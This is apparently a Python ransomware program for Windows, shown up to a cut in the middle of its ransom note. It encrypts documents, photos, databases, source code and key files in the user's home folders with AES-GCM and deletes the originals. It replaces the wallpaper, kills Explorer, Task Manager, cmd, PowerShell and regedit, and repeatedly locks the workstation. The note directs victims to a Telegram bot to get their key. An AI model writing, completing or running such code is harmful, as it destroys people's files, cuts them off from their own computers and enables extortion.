import os
import sys
import json
import base64
import threading
import subprocess
import ctypes
import winreg
from pathlib import Path
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Protocol.KDF import PBKDF2

EXT = ".pdr"
NOTE = "READ_ME_PDR.txt"
DESKTOP_WALL = "pdr_wallpaper.bmp"

TARGET_DIRS = [
    lambda: Path.home() / "Desktop",
    lambda: Path.home() / "Documents",
    lambda: Path.home() / "Downloads",
    lambda: Path.home() / "Pictures",
    lambda: Path.home() / "Music",
    lambda: Path.home() / "Videos",
    lambda: Path.home() / "OneDrive",
]
TARGET_EXTS = {
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt",
    ".rtf", ".odt", ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".mp3",
    ".mp4", ".avi", ".mkv", ".zip", ".rar", ".7z", ".tar", ".gz",
    ".db", ".sqlite", ".psd", ".ai", ".svg", ".cpp", ".py", ".js",
    ".java", ".cs", ".php", ".rb", ".go", ".rs", ".key", ".pem", ".crt",
}

def _derive(key: bytes, salt: bytes) -> bytes:
    return PBKDF2(key, salt, dkLen=32, count=100_000)

def _encrypt_file(path: Path, master: bytes) -> bool:
    try:
        if path.suffix.lower() in ("",) or path.suffix.lower() == EXT:
            return False
        if path.suffix.lower() not in TARGET_EXTS:
            return False
        if path.stat().st_size > 200 * 1024 * 1024:
            return False
        plaintext = path.read_bytes()
        salt = get_random_bytes(16)
        key = _derive(master, salt)
        nonce = get_random_bytes(12)
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        ct, tag = cipher.encrypt_and_digest(plaintext)
        blob = b"PDR1" + salt + nonce + tag + ct
        enc_path = path.with_suffix(path.suffix + EXT)
        enc_path.write_bytes(blob)
        path.unlink()
        return True
    except Exception:
        return False

def _decrypt_file(path: Path, master: bytes) -> bool:
    try:
        if path.suffix.lower() != EXT:
            return False
        blob = path.read_bytes()
        if blob[:4] != b"PDR1":
            return False
        salt, nonce, tag, ct = blob[4:20], blob[20:32], blob[32:48], blob[48:]
        key = _derive(master, salt)
        plain = AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
        orig = path.with_suffix("")
        orig.write_bytes(plain)
        path.unlink()
        return True
    except Exception:
        return False

def _wallpaper():
    """paint the screen black with a note"""
    try:
        # minimal BMP — solid black 1920x1080
        w, h = 1920, 1080
        row = b"\x00" * (w * 3)
        pad = (4 - (w * 3) % 4) % 4
        pixels = (row + b"\x00" * pad) * h
        header = b"BM" + (54 + len(pixels)).to_bytes(4, "little") + b"\x00" * 4
        header += (54).to_bytes(4, "little")
        header += (40).to_bytes(4, "little")
        header += w.to_bytes(4, "little", signed=True)
        header += h.to_bytes(4, "little", signed=True)
        header += (1).to_bytes(2, "little")
        header += (24).to_bytes(2, "little")
        header += b"\x00" * 24
        bmp = header + pixels
        out = Path(os.getenv("TEMP", "C:\\")) / DESKTOP_WALL
        out.write_bytes(bmp)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, str(out), 3)
    except Exception:
        pass

def _lock_screen_block():
    """kill common escape hatches + respawn loop"""
    for proc in ("explorer.exe", "taskmgr.exe", "cmd.exe", "powershell.exe", "regedit.exe"):
        os.system(f"taskkill /f /im {proc} >nul 2>&1")
    # infinite respawn of lock window in background thread
    def _loop():
        import time
        while True:
            try:
                ctypes.windll.user32.LockWorkStation()
            except Exception:
                pass
            time.sleep(2)
    threading.Thread(target=_loop, daemon=True).start()

def _note(path: Path, hwid: str, bot: str):
    text = (
        "=========================================\n"
        "  YOUR FILES ARE ENCRYPTED — PDR\n"
        "=========================================\n\n"
        f"HWID: {hwid}\n\n"
        "All your documents, photos and databases\n"
        "have been encrypted with AES-256-GCM.\n"
        "The decryption key is stored on a remote\n"
        "server and can only be released via the\n"
        "Telegram bot below.\n\n"
        f"Bot: @{bot}\n\n"
        "Open the bot, send your HWID, then follow\n"
